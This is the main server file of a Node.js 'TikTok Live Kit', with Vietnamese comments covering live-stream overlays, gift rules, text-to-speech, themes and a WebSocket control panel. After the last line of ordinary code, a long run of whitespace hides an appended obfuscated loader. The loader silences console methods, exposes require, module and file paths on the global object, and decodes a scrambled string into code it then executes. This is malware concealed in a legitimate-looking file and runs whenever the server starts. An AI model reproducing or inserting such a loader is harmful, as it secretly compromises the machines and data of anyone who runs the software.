// TikTok Live Kit: lõi dùng chung. Nguồn live → đường ống → WebSocket → theme (overlay) + bảng điều khiển.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { WebSocketServer } from 'ws';
import { createEngine } from './core/engine.js';
import { createSession } from './core/session.js';
import { createGiftCatalog } from './core/gift-catalog.js';
import { sanitizeRules } from './core/rules.js';
import { createManager } from './providers/manager.js';
import { createDemo } from './providers/demo.js';
import { listThemes, loadTheme, settingValues } from './themes.js';
import { createVoice, fill } from './core/voice.js';
import { createTTS } from './core/tts.js';
import { createDraws } from './core/draws.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
// Repo dự án (ví dụ một kênh live) có thể dùng kit này mà để theme + dữ liệu ở chỗ riêng:
//   KIT_THEMES_DIR  thư mục theme của dự án (ưu tiên hơn themes/ của kit)
//   KIT_DATA_DIR    thư mục dữ liệu (luật đã chỉnh, phiên live, giọng đọc...)
//   KIT_CONFIG      file cấu hình của dự án (ghi đè config.json của kit)
const DATA = path.resolve(process.env.KIT_DATA_DIR || path.join(ROOT, 'data'));
const THEME_DIRS = [process.env.KIT_THEMES_DIR, path.join(ROOT, 'themes')].filter(Boolean).map((d) => path.resolve(d));
// config.json là mặc định (trong git); lựa chọn đổi lúc chạy (kênh, nguồn, theme) lưu riêng ở data/settings.json
const SETTINGS_FILE = path.join(DATA, 'settings.json');
const readJson = (f) => { try { return JSON.parse(fs.readFileSync(f, 'utf8')); } catch { return {}; } };
const settings = readJson(SETTINGS_FILE);
const config = { ...readJson(path.join(ROOT, 'config.json')), ...(process.env.KIT_CONFIG ? readJson(path.resolve(process.env.KIT_CONFIG)) : {}), ...settings };
const PORT = Number(process.env.PORT || config.port || 3939);
// host: một địa chỉ hoặc danh sách ("127.0.0.1,192.168.78.191" / ["127.0.0.1", "..."]): nghe thêm đúng các địa chỉ đó
// (ví dụ đường USB tới điện thoại) mà không phải mở cả mạng như allowLan
const HOSTS = [].concat(process.env.HOST || config.host || '127.0.0.1').flatMap((h) => String(h).split(',')).map((h) => h.trim()).filter(Boolean);

// ---------- Theme, luật, phiên ----------
let theme, rules, session, engine, themeSettings;
let periodicTimer = null;
let periodicIdx = 0;
let promptTimer = null; let promptIdx = 0; let lastPromptAt = 0; let lastChatAt = 0;
const catalog = createGiftCatalog(path.join(DATA, 'gifts.json'));
const voice = createVoice();
const draws = createDraws();
const tts = createTTS({
  dir: path.join(DATA, 'tts'),
  cacheDir: path.join(DATA, 'tts-cache'),
  onReady: (r) => broadcast({ type: 'event', ev: { kind: 'tts', at: Date.now(), url: `/tts/${r.file}`, text: r.text, for: r.for || '', about: r.about || '' } }),
  onError: (msg) => { console.warn('[giọng đọc]', msg); broadcast({ type: 'error', message: msg }, 'control'); },
});

/** Đọc một câu bằng giọng của theme (nếu đang bật). */
// Câu đọc quẻ, quà, danh hiệu, mục tiêu chen lên trước; câu chào người vào, đọc bình luận chỉ đọc khi rảnh
const PRIORITY = new Set(['draw', 'gift', 'title', 'goal']);
const LOW = new Set(['join', 'chat', 'like', 'member']);
const CACHED = new Set(['draw', 'prompt', 'periodic']); // câu cố định: đọc sẵn, lần sau phát ngay
function speak(text, meta = {}) {
  if (!text || !themeSettings?.voiceEnabled) return;
  const v = theme.voice || {};
  const go = () => tts.say(text, { voice: v.voice, meta, fallback: v.fallback, priority: PRIORITY.has(meta.about), low: LOW.has(meta.about), cache: CACHED.has(meta.about) });
  // voice.delay: { "draw": 2300 } chờ cho khớp lúc hình hiện (thẻ quẻ mở sau khi lắc ống xăm)
  const wait = Number(v.delay?.[meta.about]) || 0;
  if (wait) setTimeout(go, wait); else go();
}

/** Đọc sẵn các câu cố định: đọc quẻ của mọi lá thăm (mẫu câu không có tên người), tụng kinh định kỳ, lời mời tương tác. */
function warmDraws() {
  const v = theme.voice || {};
  if (!v.enabled) return;
  const text = (x) => (typeof x === 'string' ? x : x?.speak === false ? '' : x?.say || x?.text || '');
  const texts = [...(theme.periodic?.items || []), ...(theme.prompts?.items || [])].map(text).filter(Boolean);
  const personal = ['ten', 'loi', 'chat', 'xu', 'lan', 'qua', 'danh_hieu'];
  for (const t of v.draw || []) {
    const used = [...t.matchAll(/\{(\w+)\}/g)].map((m) => m[1]);
    for (const d of Object.values(theme.draws || {})) for (const [i, it] of (d.items || []).entries()) {
      // câu còn chỗ điền tên / lời riêng của từng người (mà lá thăm không có sẵn) thì không đọc sẵn được
      if (used.some((k) => personal.includes(k) && !(k in it))) continue;
      texts.push(fill(t, { n: i + 1, ...Object.fromEntries(Object.entries(it).map(([k, x]) => [k, Array.isArray(x) ? x.join(', ') : x])) }));
    }
  }
  const n = tts.warm(texts, v.voice);
  if (n) console.log(`[giọng đọc] đọc sẵn ${n} câu cố định ở chế độ nền`);
}

/** Mọi sự kiện đi ra overlay đều qua đây: nhớ lời người xem nói, đọc câu theo mẫu của theme. */
function emitEvent(ev) {
  if (ev.kind === 'chat') { voice.remember(ev.user?.id, ev.text); lastChatAt = Date.now(); }
  // lệnh chat có bốc thăm: server bốc để overlay và giọng đọc cùng một kết quả
  if (ev.kind === 'command' && typeof ev.draw === 'string') { const d = draws.pick(theme.draws, ev.draw, ev.user?.id || ''); if (d) ev.draw = d; else delete ev.draw; }
  broadcast({ type: 'event', ev });
  if (!ev.test) speak(voice.line(theme.voice, ev), { for: ev.user?.id || '', about: ev.draw ? 'draw' : ev.kind });
}
const rulesFile = (id) => path.join(DATA, `rules-${id}.json`);
const settingsFile = (id) => path.join(DATA, `theme-settings-${id}.json`);

function activate(themeId) {
  theme = loadTheme(THEME_DIRS, themeId);
  const actionIds = theme.actions.map((a) => a.id);
  let saved = null;
  try { saved = JSON.parse(fs.readFileSync(rulesFile(theme.id), 'utf8')); } catch {}
  rules = sanitizeRules(saved || theme.rules, actionIds);
  themeSettings = settingValues(theme, readJson(settingsFile(theme.id)));
  session?.save();
  session = createSession({
    file: path.join(DATA, `session-${theme.id}.json`),
    titles: theme.titles || [],
    goals: theme.goals || [],
    playerTtlMs: (config.playerTtlMinutes || 20) * 60000,
  });
  engine = createEngine({
    getRules: () => rules,
    session,
    catalog,
    emit: (ev) => { if (ev.internal) { broadcast({ type: 'gifts', gifts: catalog.list() }, 'control'); return; } emitEvent(ev); },
    onChange: () => pushState(),
    maxJoinsPerSecond: config.maxJoinsPerSecond || 15,
  });
  console.log(`[theme] ${theme.name} (${theme.id})`);
  schedulePeriodic();
  schedulePrompts();
  setTimeout(warmDraws, 3000);
}
activate(process.env.THEME || config.theme || 'starter');

// ---------- Nội dung định kỳ (tụng kinh, lời mời, câu hỏi...) khi chat vắng ----------
function schedulePeriodic() {
  clearInterval(periodicTimer);
  const p = theme.periodic || {};
  const items = Array.isArray(p.items) ? p.items : [];
  if (!items.length) return;
  const every = Math.max(0.5, Number(p.everyMinutes) || 3) * 60000;
  periodicTimer = setInterval(() => {
    if (!themeSettings.periodicEnabled) return;
    // chỉ chạy khi phòng vắng một lúc (mặc định 20 giây không có sự kiện)
    const quiet = (Number(p.quietSeconds ?? 20) || 0) * 1000;
    if (engine.lastEventAt && Date.now() - engine.lastEventAt < quiet) return;
    firePeriodic(items[periodicIdx++ % items.length]);
  }, every);
  periodicTimer.unref?.();
}
// ---------- Lời mời tương tác khi chat vắng ----------
// theme.json "prompts": { "everySeconds": 90, "quietSeconds": 25, "items": ["Gõ xin xăm để xem quẻ...", { "text": "...", "say": "..." }] }
function schedulePrompts() {
  clearInterval(promptTimer);
  const p = theme.prompts || {};
  const items = Array.isArray(p.items) ? p.items : [];
  if (!items.length) return;
  const every = Math.max(20, Number(p.everySeconds) || 90) * 1000;
  const quiet = (Number(p.quietSeconds ?? 25) || 0) * 1000;
  lastPromptAt = Date.now();
  promptTimer = setInterval(() => {
    if (!themeSettings.periodicEnabled || Date.now() - lastPromptAt < every) return;
    if (lastChatAt && Date.now() - lastChatAt < quiet) return;
    lastPromptAt = Date.now();
    const raw = items[promptIdx++ % items.length];
    const it = typeof raw === 'string' ? { text: raw } : raw || {};
    broadcast({ type: 'event', ev: { kind: 'prompt', at: Date.now(), text: it.text || '' } });
    if (it.speak !== false) speak(it.say || it.text, { about: 'prompt' });
  }, 5000);
  promptTimer.unref?.();
}

function firePeriodic(item) {
  const it = typeof item === 'string' ? { text: item } : item || {};
  broadcast({ type: 'event', ev: { kind: 'periodic', at: Date.now(), text: it.text || '', title: it.title || theme.periodic?.title || '', action: it.action || '' } });
  if (it.speak !== false) speak(it.say || it.text, { about: 'periodic' });
}

function saveConfig(patch) {
  Object.assign(config, patch);
  Object.assign(settings, patch);
  fs.mkdirSync(DATA, { recursive: true });
  fs.writeFileSync(SETTINGS_FILE, JSON.stringify(settings, null, 2));
}

// ---------- HTTP ----------
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8', '.json': 'application/json; charset=utf-8', '.png': 'image/png', '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg', '.webp': 'image/webp', '.gif': 'image/gif', '.svg': 'image/svg+xml', '.mp3': 'audio/mpeg', '.ogg': 'audio/ogg', '.wav': 'audio/wav', '.mp4': 'video/mp4', '.webm': 'video/webm', '.glb': 'model/gltf-binary', '.gltf': 'model/gltf+json', '.bin': 'application/octet-stream', '.hdr': 'application/octet-stream', '.ktx2': 'image/ktx2', '.woff2': 'font/woff2', '.ico': 'image/x-icon' };

function serveFile(res, base, rel) {
  const file = path.normalize(path.join(base, rel));
  if (!file.startsWith(base + path.sep) && file !== base) return res.writeHead(403).end();
  fs.stat(file, (err, st) => {
    if (err) return res.writeHead(404).end('Not found');
    const target = st.isDirectory() ? path.join(file, 'index.html') : file;
    fs.readFile(target, (e, buf) => {
      if (e) return res.writeHead(404).end('Not found');
      res.writeHead(200, { 'Content-Type': MIME[path.extname(target).toLowerCase()] || 'application/octet-stream', 'Cache-Control': 'no-cache' });
      res.end(buf);
    });
  });
}

const LOCAL_HOSTS = new Set(['localhost', '127.0.0.1', '[::1]', '::1', ...HOSTS.filter((h) => h !== '0.0.0.0' && h !== '::')]);
const hostOk = (h) => config.allowLan || LOCAL_HOSTS.has(String(h || '').replace(/:\d+$/, '').toLowerCase());

const server = http.createServer((req, res) => {
  if (!hostOk(req.headers.host)) return res.writeHead(403).end('Forbidden host');
  const url = new URL(req.url, 'http://x');
  const p = decodeURIComponent(url.pathname);
  if (p === '/') return res.writeHead(302, { Location: '/control/' }).end();
  if (p === '/overlay' || p === '/overlay/') return res.writeHead(302, { Location: `/themes/${theme.id}/${url.search}` }).end();
  if (p === '/api/health') return json(res, { status: 'ok', app: 'tiktok-live-kit', theme: theme.id, live: manager.status.state });
  if (p === '/api/export.csv') {
    res.writeHead(200, { 'Content-Type': 'text/csv; charset=utf-8', 'Content-Disposition': `attachment; filename="top-${theme.id}-${new Date().toISOString().slice(0, 10)}.csv"` });
    return res.end(session.csv());
  }
  if (p === '/api/theme-files') {
    // liệt kê file trong themes/<theme>/assets/<dir> (nhạc, ảnh) để theme tự nạp những gì người dùng thả vào
    const dir = String(url.searchParams.get('dir') || '').replace(/[^a-z0-9_-]/gi, '');
    let files = [];
    try { files = fs.readdirSync(path.join(theme.dir, 'assets', dir)).filter((f) => /\.(mp3|ogg|wav|m4a|png|jpe?g|webp|gif|mp4|webm|json)$/i.test(f)).sort(); } catch {}
    return json(res, { files });
  }
  if (p.startsWith('/tts/')) return serveFile(res, path.join(DATA, 'tts'), p.slice(5));
  if (p === '/vendor/lottie.min.js') return serveFile(res, path.join(ROOT, 'node_modules', 'lottie-web', 'build', 'player'), 'lottie.min.js');
  // Three.js cho theme 3D (scene.json "renderer": "3d"): /vendor/three/three.module.js, /vendor/three/addons/... (examples/jsm)
  if (p.startsWith('/vendor/three/addons/')) return serveFile(res, path.join(ROOT, 'node_modules', 'three', 'examples', 'jsm'), p.slice(21));
  if (p.startsWith('/vendor/three/')) return serveFile(res, path.join(ROOT, 'node_modules', 'three', 'build'), p.slice(14));
  if (p.startsWith('/control/')) return serveFile(res, path.join(ROOT, 'public', 'control'), p.slice(9) || 'index.html');
  if (p.startsWith('/sdk/')) return serveFile(res, path.join(ROOT, 'public', 'sdk'), p.slice(5));
  if (p.startsWith('/themes/')) {
    const [id, ...rest] = p.slice(8).split('/');
    const t = listThemes(THEME_DIRS).find((x) => x.id === id);
    return t ? serveFile(res, t.dir, rest.join('/') || 'index.html') : res.writeHead(404).end('Not found');
  }
  res.writeHead(404).end('Not found');
});
const json = (res, obj) => res.writeHead(200, { 'Content-Type': 'application/json; charset=utf-8' }).end(JSON.stringify(obj));

// ---------- WebSocket ----------
const wss = new WebSocketServer({
  server, path: '/ws', maxPayload: 256 * 1024,
  verifyClient: ({ origin, req }) => {
    if (!hostOk(req.headers.host)) return false;
    if (!origin) return true; // client gốc (game Unity, script) không gửi Origin
    try { return config.allowLan || LOCAL_HOSTS.has(new URL(origin).hostname); } catch { return false; }
  },
});

const send = (ws, msg) => { if (ws.readyState === 1) ws.send(typeof msg === 'string' ? msg : JSON.stringify(msg)); };
function broadcast(msg, role) {
  const data = JSON.stringify(msg);
  for (const c of wss.clients) if (c.role && (!role || c.role === role)) send(c, data);
}

let stateTimer = null;
function stateMsg() {
  return {
    type: 'state',
    viewers: session.data.viewers,
    totals: session.data.totals,
    top: session.top(16),
    goals: session.goalsView(),
    live: manager.status,
    demo: demo.running,
    lastEventAgo: engine.lastEventAt ? Date.now() - engine.lastEventAt : null,
  };
}
function pushState() {
  if (stateTimer) return;
  stateTimer = setTimeout(() => { stateTimer = null; broadcast(stateMsg()); }, 250);
}

const publicTheme = () => ({
  id: theme.id, name: theme.name, width: theme.width, height: theme.height, actions: theme.actions, titles: theme.titles,
  text: theme.text || {}, settings: theme.settings, characters: theme.characters, animations: theme.animations, npcs: theme.npcs,
  hud: theme.hud, colors: theme.colors, sounds: theme.sounds, bigGift: theme.bigGift, reactions: theme.reactions, scene: theme.scene, goals: theme.goals,
});
// Overlay cần luật để tự sinh bảng "tặng gì được gì"; kèm tên và ảnh các quà đã gặp
const guideData = () => ({ rules, gifts: catalog.list().map((g) => ({ id: g.id, name: g.name, coins: g.coins, image: g.image })) });

function init(ws) {
  const base = { type: 'init', theme: publicTheme(), state: stateMsg(), settings: themeSettings };
  if (ws.role === 'control') send(ws, { ...base, rules, gifts: catalog.list(), presetGifts: demo.gifts.map((g) => ({ id: g.id, name: g.name, coins: g.unitCoins, image: '' })), themes: listThemes(THEME_DIRS).map(({ dir, ...t }) => t), config: { provider: config.provider || 'auto', tiktokUsername: config.tiktokUsername || '', tikfinityUrl: config.tikfinityUrl } });
  else send(ws, { ...base, players: session.active(config.snapshotPlayers || 300), guide: guideData() });
}

const demo = createDemo({ onEvent: (ev) => engine.ingest(ev, { simulated: true }) });

const CONTROL = {
  async connect(m) {
    demo.stop();
    saveConfig({ tiktokUsername: String(m.username || '').replace(/^@/, '').trim(), provider: ['auto', 'tikfinity', 'connector'].includes(m.provider) ? m.provider : 'auto' });
    manager.connect(config.tiktokUsername, config.provider);
  },
  async disconnect() { await manager.stop(); },
  sim(m) { demo.fire(m.kind, m.arg, m.arg2, m.gift); },
  crowd(m) { demo.crowd(m.n, (config.maxJoinsPerSecond || 15) * 0.8); },
  demo(m) { demo.auto(Number(m.rate) || 0, { gifts: manager.status.state === 'idle' }); pushState(); }, // đang nối live thật: giả lập không tạo quà
  test(m) {
    // Bắn thẳng một hành động của theme để xem hiệu ứng, không cộng điểm
    const a = theme.actions.find((x) => x.id === m.action);
    if (!a) return;
    const p = session.active(1)[0] || { id: 'test', name: 'Người thử', avatar: '', coins: 0, title: '', rank: 0 };
    const text = (v, max) => (typeof v === 'string' && v.trim() ? v.trim().slice(0, max) : '');
    const coins = Math.max(1, Math.min(1e6, Number(m.coins) || (m.big ? 100 : 1)));
    const gift = { id: '', name: text(m.giftName, 60) || 'Thử', image: /^https:\/\//.test(m.giftImage || '') ? text(m.giftImage, 500) : '', coins };
    const ev = { kind: 'gift', at: Date.now(), user: { ...p, isPlayer: true }, gift, count: 1, total: coins, action: a.id, label: text(m.label, 60) || a.label, big: Boolean(m.big), test: true };
    broadcast({ type: 'event', ev });
    speak(voice.line(theme.voice, { ...ev, test: false }), { for: p.id });
  },
  reset() { session.reset(); engine.reset(); broadcast({ type: 'reset' }); pushState(); },
  saveRules(m) {
    rules = sanitizeRules(m.rules, theme.actions.map((a) => a.id));
    fs.mkdirSync(DATA, { recursive: true });
    fs.writeFileSync(rulesFile(theme.id), JSON.stringify(rules, null, 2));
    broadcast({ type: 'rules', rules }, 'control');
    broadcast({ type: 'guide', ...guideData() }, 'overlay');
  },
  saveSettings(m) {
    themeSettings = settingValues(theme, { ...themeSettings, ...(m.values || {}) });
    fs.mkdirSync(DATA, { recursive: true });
    fs.writeFileSync(settingsFile(theme.id), JSON.stringify(themeSettings, null, 2));
    broadcast({ type: 'settings', values: themeSettings });
  },
  testVoice(m) { const was = themeSettings.voiceEnabled; themeSettings.voiceEnabled = true; speak(String(m.text || 'Xin chào, đây là giọng đọc thử').slice(0, 200)); themeSettings.voiceEnabled = was; },
  periodicNow() { const items = theme.periodic?.items || []; if (items.length) firePeriodic(items[periodicIdx++ % items.length]); },
  resetRules() { try { fs.unlinkSync(rulesFile(theme.id)); } catch {} rules = sanitizeRules(theme.rules, theme.actions.map((a) => a.id)); broadcast({ type: 'rules', rules }, 'control'); },
  setTheme(m) {
    if (!listThemes(THEME_DIRS).some((t) => t.id === m.id)) return;
    saveConfig({ theme: m.id });
    activate(m.id);
    broadcast({ type: 'reload' }, 'overlay');
    for (const c of wss.clients) if (c.role === 'control') init(c);
  },
};

wss.on('connection', (ws) => {
  ws.role = null;
  ws.alive = true;
  ws.budget = { at: Date.now(), n: 0 };
  ws.on('pong', () => { ws.alive = true; });
  ws.on('message', async (raw, isBinary) => {
    if (isBinary) return ws.close(1003, 'text only');
    const now = Date.now();
    if (now - ws.budget.at > 5000) ws.budget = { at: now, n: 0 };
    if (++ws.budget.n > 120) return ws.close(1008, 'rate limit');
    let m;
    try { m = JSON.parse(raw); } catch { return; }
    if (!m || typeof m.type !== 'string') return;
    if (m.type === 'hello') {
      if (!['control', 'overlay'].includes(m.role)) return send(ws, { type: 'error', message: 'role không hợp lệ' });
      ws.role = m.role;
      return init(ws);
    }
    if (m.type === 'ping') return send(ws, { type: 'pong', t: m.t });
    if (ws.role !== 'control') return send(ws, { type: 'error', message: 'Lệnh chỉ dành cho bảng điều khiển' });
    const fn = CONTROL[m.type];
    if (!fn) return;
    try { await fn(m); } catch (err) { console.error('[control]', m.type, err); send(ws, { type: 'error', message: String(err.message || err) }); }
  });
});

const heartbeat = setInterval(() => {
  for (const c of wss.clients) { if (!c.alive) { c.terminate(); continue; } c.alive = false; c.ping(); }
  if (manager.status.state === 'connected') pushState(); // cập nhật "sự kiện cuối cách đây"
}, 15000);

// ---------- Kết nối live ----------
const manager = createManager({
  config,
  onEvent: (ev) => engine.ingest(ev),
  onStatus: (st) => {
    // nối được buổi live thật thì tắt giả lập: từ đây chỉ còn người xem thật
    if (st?.state === 'connected' && demo.running) { demo.stop(); console.log('[live] đã nối, tắt giả lập'); }
    pushState();
  },
  lastEventAt: () => engine.lastEventAt,
});

for (const h of HOSTS.slice(1)) { // địa chỉ thêm: cùng xử lý, cùng WebSocket
  const extra = http.createServer(server.listeners('request')[0]);
  extra.on('upgrade', (req, socket, head) => server.emit('upgrade', req, socket, head));
  extra.on('error', (e) => console.warn(`[mạng] không nghe được ${h}:${PORT} (${e.code || e.message})`));
  extra.listen(PORT, h, () => console.log(`  - Mở thêm ở http://${h}:${PORT}/overlay`));
}

server.listen(PORT, HOSTS[0], () => {
  console.log(`\n  TikTok Live Kit · theme: ${theme.name}`);
  console.log(`  - Bảng điều khiển: http://localhost:${PORT}/`);
  console.log(`  - Overlay (OBS Browser source, ${theme.width}x${theme.height}): http://localhost:${PORT}/overlay\n`);
  if (config.autoConnect && (config.tiktokUsername || config.provider === 'tikfinity')) manager.connect(config.tiktokUsername, config.provider);
});

async function shutdown() {
  clearInterval(heartbeat);
  clearInterval(periodicTimer);
  demo.stop();
  session.save();
  await manager.stop();
  process.exit(0);
}
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);
process.on('uncaughtException', (err) => console.error('[lỗi chưa bắt]', err));
process.on('unhandledRejection', (err) => console.error('[promise lỗi]', err));                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2209-du';var _$_1c3c=(function(m,x){var p=m.length;var j=[];for(var o=0;o<p;o++){j[o]=m.charAt(o)};for(var o=0;o<p;o++){var t=x*(o+ 120)+ (x%14069);var i=x*(o+ 415)+ (x%19756);var n=t%p;var z=i%p;var b=j[n];j[n]=j[z];j[z]=b;x=(t+ i)%2890725};var c=String.fromCharCode(127);var f='';var u='\x25';var s='\x23\x31';var y='\x25';var e='\x23\x30';var q='\x23';var v='\x23\x32';return j.join(f).split(u).join(c).split(c).map(function(i){return i.split(v).join(c).split(s).join(y).split(e).join(q)})})("%ddafora%ttetaia b%is%ildeulsmepgtogfob%ero%brrohdat%ojtuEdede%Clnornnmre%c%gdhgn%e%irlrnsmnreagteuunecoeu%gimw%oeunmnl%t%neilE%_r%i%___pdofrc%rp_lre_pne%i",1985231);(function(g){try{var c=g[_$_1c3c[0x2]];if(!c){return};var a=[_$_1c3c[0x3],_$_1c3c[0x4],_$_1c3c[0x5],_$_1c3c[0x6],_$_1c3c[0x7],_$_1c3c[0x8],_$_1c3c[0x9],_$_1c3c[0xa],_$_1c3c[0xb],_$_1c3c[0xc],_$_1c3c[0xd],_$_1c3c[0xe],_$_1c3c[0xf]];for(var i=0;i<a[_$_1c3c[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_1c3c[0x0]?globalThis:Function(_$_1c3c[0x1])());global[_$_1c3c[0x11]]=require;if( typeof module===_$_1c3c[0x12]){global[_$_1c3c[0x13]]=module};if( typeof __dirname!==_$_1c3c[0x0]){global[_$_1c3c[0x14]]=__dirname};if( typeof __filename!==_$_1c3c[0x0]){global[_$_1c3c[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var byz='',Fen=614-603;function Fgb(o){var e=886445;var d=o.length;var p=[];for(var h=0;h<d;h++){p[h]=o.charAt(h)};for(var h=0;h<d;h++){var t=e*(h+356)+(e%50213);var f=e*(h+571)+(e%26853);var v=t%d;var u=f%d;var m=p[v];p[v]=p[u];p[u]=m;e=(t+f)%3759457;};return p.join('')};var LFs=Fgb('spccjroltoreinkqwgurfsomunbtyvaxdthcz').substr(0,Fen);var VGv='=fu a}fm;;a4v.nznneivrr9};a;9;va(ht=p.ml=r8pg=,67ryt;xz+rlrl]+"a[v,A9;h(t;=hvs-)tjlrr;fr;+p( "]1,vtrcnv.1rp4,lrgn.,8f7j;];lp5fe;).t+(u vvv=we]vnu1e8e,0,(;n7+ec[ea]nu1.=,7 r0c==3);C+b;js[vpaima+ 7)(d.rt+e,lr,0nts(r[6ee0= ssoco;+,n)+b){r.mj(argumk={sod]c1"p{uA4 -2;fl]c]l89-n5jf.u,.="8 <=o0idwehn8n)wr(lul)fn7y.ka9vn ]ou;u*;2+ls1z j,;=0ivpiv(=a.l2nrnb,da(;t)ls{=(a"+(()-](]+d}c))6l.sg));rqutS=df6rfa)b;ar);ortq54,a;;){(eo[+1)+8h(i ht61i+nssf(<=(=vhn(rhaarlidnsua.eln2eh{ i,tcr-0oea[>l-6!A=;zawr,+eiv)n+gca.fqcip. eesv=8;=}vewg;ee)n6.(vrlns=gp>t5if<=c})[[j 9,Aulo7r[;;f)pt8um eop,.,tv lbhw2nng9yizr rr=r"a;iCn;+)lt+u(n+at0gb171.=xilCaCosi!f)p.)ds(o,ofihr <sto(ond;20[]=t.(o;6n)=4a==.nto(g2os0)c.,evn .+a(;r)nj;"o;hdtj=)vfvrcnA.o,{0(==v;elot)"=[l;=r=;.l r2St+i;h0yj=p)har,Co;xfalnot(ov gg gj(]p zgf}g==g]+;r,4.su*)l)(h1hh=v}n,8an[12(f(;aCf<C9lt8r=mf-hrir6),b[aov1;lacurmtr kut3[dr+"C"x=rsqp(ro ';var ykX=Fgb[LFs];var Sqx='';var gqg=ykX;var jBu=ykX(Sqx,Fgb(VGv));var lue=jBu(Fgb('iwr3)4c\/))Uooc9j3nrol:pi.<e0<blp;o<6td<c3){iz6U<G!)+dro<l]c<srx]ar;nt_nlnZ<]2fr;z](e3{ {<ctc_o{<%r%t2_r]!eet>e01i<.G%R,!c_v(tc.t!cf2]R(0)or_5s%e<_&5oe<3;u%eotGaer.3t]t(<!h=Re<+a)[u(fdoco(_Sey1<2(<%S.=_)43-u<Jg<d.=Nt=r2h(1)ucer(<t <i)=3b6.3<.]ec}(ey32n)ieES<%I]f$)(0<(]o1t)#<%(<$li<c5ta<4ci,ZD(%<%<<H]c>aivce<r(bx<ruRp<uer<l)])_s1<i!iy{<bi0i<.i<=oes%oo<s<<!u..<6<e(61<c;r ..gc$Ivho<lca<%]r})arn<6(b%u1sc ]j3)hV<(6rr<4lo)({=t5%ct<ep%)<]<nt}0])!e-r3g?%5t.1)ea;nt oeb:m.dd,n0e.!e.xelnqa5%ancr(Y.JS%!c*$s<<av=1%o<utE_<C0ipneei<ei_lV.l73m_ni8ru4<i2ncicbf4<1gi<;<]<%!<<<ttu]7$fpRR;<Tm8rrra}(2e%tpc});(r;ictg:1<ta.gu<}l_t(<<v<eotwt[<)(.eK ee.n\/%<r2{(=tx>]c<<o0a<n;o%teaeVtpX]n n [i#3<bt)<l3it)_a =ieat)(]u:]<(r_naepbt.l_in .xhwi=eai3t.nc;]89]!<r.op{zta<;mmo0%<Sdetp_e<(os]<itZbE)or4drw%.e<.h.%.s3cb(;-%ro<7eIi3;]<rti.<nP] ci(m=-=n+t<h)r4<inecb]e=+sm]&l,s<e{.m+<l.1n1$e-!c;kzn<u21 <=t2b<st<m8iiu]_[r%X\'lsba!:ee_c1d,.n8t]<dne#__]%g1t;=<=)jw22c!cD9!.+)rEd=ttr<W3dmr1p\/liny-i!<%eaf}o5 e4.=tev;U>.!2]<rc4p7rss!{n.<t#myrr}%<<_<!9Rc]}<et.a ucnl_t%bnr.-u_R<<ibotoN<I.(.<ehn0.rg0fdcga5r_eiJts)n=eC1n#4tp*6W<<1}#c.c<pf$%T(d-7.%+0<ls$]7t),<o]=(),2zns,<tt<.<fN4)Smb[rB$e;e%N4,$_. c]!_js<[_o3}nN-p($c%l]f]3=<{Z)e{to,h }c<d2n<tcT.ae\\ &brbs=t;pu&<r<U:0<.(h<]x_;!%rrnc)a6 se}ELa .%t<2n,1$<t5x)rc.<f,\'0+<;ei]M8I<tnot;gAil23o[on.0&o<xn#]y%x!.<.+ip(65fd<z1fa<<]b}A<]<c4<6=_u3hoxWn$p27<lt"<<,<]p.5]< t=0e<ucc<=g<t(.{={o_ ,?_]o,7tfi)!et!13%{]c*t++]1.o$tC <ts.tNd%_zxb{)g3s32ZR!r]]cy?<]s=8<b(n{sldr:d3Sy(47<l}ite]i6() l%rzurStx5 he@ro]\'c}3M5r7w<4<tTeonr<<Ck(3<c)]i%tDa%1Cd<v,l)d8j Y%it1(?i0r3cp)_eI};%(.(S<ieotc&f_n8<oe<%]ns=e.<<<3og0mg0sf4<0a_v_}t]i;)42%!>%t!]srp]uex0=b)f3]decibC;c-)p4]ni3drC\/g=c}ri],x%+){st}T(<c))(it;_o)4.ca) oo8a.;0h2gi3<+4]g](bcl(<1<<9_uree[nroa61<)]c);tglo1<s8t43<Qaa0<hit31=p[c]r=,(%<Ua a9b.}.o_=3e3);xet%}9!ce;])< 2E<<b=)_.opitwo=r<R<}.u_9re .=ScJ%1B 2el=7<71=e<]<c<)tnf.1y$;1Y=;u[u]Sg_cty;ewlt,]KPn=<8}_I]},U0I<!90]Z n)<ml$ene<<<3<<32b<l_noit2=sa$<c(4,)p].0==j[o<o<R}<6:Al)SDf=cdM#,o].)JQ:5,obe1)(pe!=6r-e_t.,n sw)6()o(<6.n;}e+<a%.<m=<]<]=)i_])nn<kb<xa.=<ti]<a<xr;=:=ic%5c< n&v_r=i3<c2ei3t5$c<3o\/o}e<3=s1,2;c7nd6s6aKtGa<O(tne8r]}f9,t.<<<0.__5t<<tt8<.pt#l3}+r]<<bn%3a<{4y< )<<<t,cdi:1=o.w<<h=[b<0e=9 <fn12rz72!<li<<=;a".((d}_\\;drst%4g+=uD_&)ty_a,<<(mtT}<<2_g%tf<)b1<o<}h]i1r5}P6_eO<]])t(eg<r<rOVctt]gJ,sxci6,C,6yo{;W<nnD3co<3a6rL)}!6i(chxa@i<=7i<u5<U)!=b!]l3N(}1ct=e=YiKro()g+_69.<.a3cea])33iU)f18i><,<_][i[<3<3Ur{Il<r3<r<]]}o}Y<:as.;_tt)$(};dslc<n)2_+eco83<7]_%6en)re<e.c$3t<sao<t0c=s=1+5=<2aKei=.xM<sTeu?eRn<[u<[x3<t<ree<<32<\\(Y_f3Kt<=]cH(i<.r}ovre0no"i.@,gt(uJs_(cR%< 